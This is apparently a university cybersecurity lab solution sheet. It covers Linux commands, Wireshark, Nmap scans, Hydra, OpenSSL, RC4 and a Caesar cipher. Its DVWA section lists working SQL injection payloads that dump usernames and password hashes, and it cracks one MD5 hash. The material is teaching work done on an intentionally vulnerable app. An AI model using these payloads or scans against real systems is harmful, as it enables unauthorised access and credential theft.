# Cyber Security Lab — SET 3 (Solutions)

Siddaganga Institute of Technology — CYBER SECURITY (S7CSI03) Laboratory

> Perform all tasks only on your own authorised lab machine / DVWA.
> Q5 here is Hydra (the excluded Burp Suite item was a different Q5).

## Q1 — Linux Commands → [`01_linux_commands.sh`](01_linux_commands.sh)
| Task | Command |
|---|---|
| a) Extract tar archive | `tar -xvf archive.tar` |
| b) Zip / Unzip files | `zip out.zip file` / `unzip out.zip` |
| c) Close terminal | `exit` |
| d) Permissions & Ownership | `chmod 755 file` / `chown user:group file` |

## Q2 — Wireshark: TCP Analysis (GUI)
Apply display filter `tcp`. Expand "Transmission Control Protocol" to read ports and flags.

- a) Client (source) IP and TCP port from the selected packet, e.g. source IP `192.168.1.10`, source port `49152`.
- b) TCP 3-way handshake:

| Segment | Flags set | Meaning |
|---|---|---|
| 1st (Client → Server) | SYN | Request to start connection |
| 2nd (Server → Client) | SYN + ACK | Acknowledge + agree |
| 3rd (Client → Server) | ACK | Connection established |

Push/Fin are not set during the handshake.

## Q3 — Nmap → [`03_nmap.sh`](03_nmap.sh)
| Task | Command |
|---|---|
| a) Aggressive scan | `nmap -A 192.168.225.10` |
| b) Ping scan (hosts alive) | `nmap -sn 192.168.225.0/24` |
| c) Service/version detection | `nmap -sV 192.168.225.10` |
| d) UDP + host-discovery scan | `nmap -sU -sn -p 53 192.168.225.10` |

## Q5 — Hydra: Password Cracking → [`05_hydra.sh`](05_hydra.sh)

## Q6 — DVWA: SQL Injection (GUI)
Set DVWA Security = Low → Vulnerabilities → SQL Injection.

| Task | Payload |
|---|---|
| a) Fetch 2nd user details | `2` |
| b) Retrieve all records | `1' OR '1'='1' -- -` |
| c) Number of columns | `1' ORDER BY 1 -- -` then 2, then 3 → error at 3 → columns = 2 |
| d) Current database name | `1' UNION SELECT 1,database() #` → dvwa |
| e) Usernames + password hashes | `1' UNION SELECT user,password FROM users #` |
| f) Crack a hash (CrackStation) | `5f4dcc3b5aa765d61d8327deb882cf99` → password |

## Q7 — OpenSSL: RSA → [`07_openssl_rsa.sh`](07_openssl_rsa.sh)

## Q8 — CyberChef: RC4 (GUI)
| Parameter | Value |
|---|---|
| Operation | RC4 |
| Passphrase | `SecretKey` |
| Input format | Latin1 |
| Output format | Latin1 (or Hex) |

Input: `HELLO WORLD` → encrypted ciphertext (same passphrase decrypts it back).

## Q9 — Caesar Cipher (Python) → [`09_caesar_cipher.py`](09_caesar_cipher.py)
```
python3 09_caesar_cipher.py
```
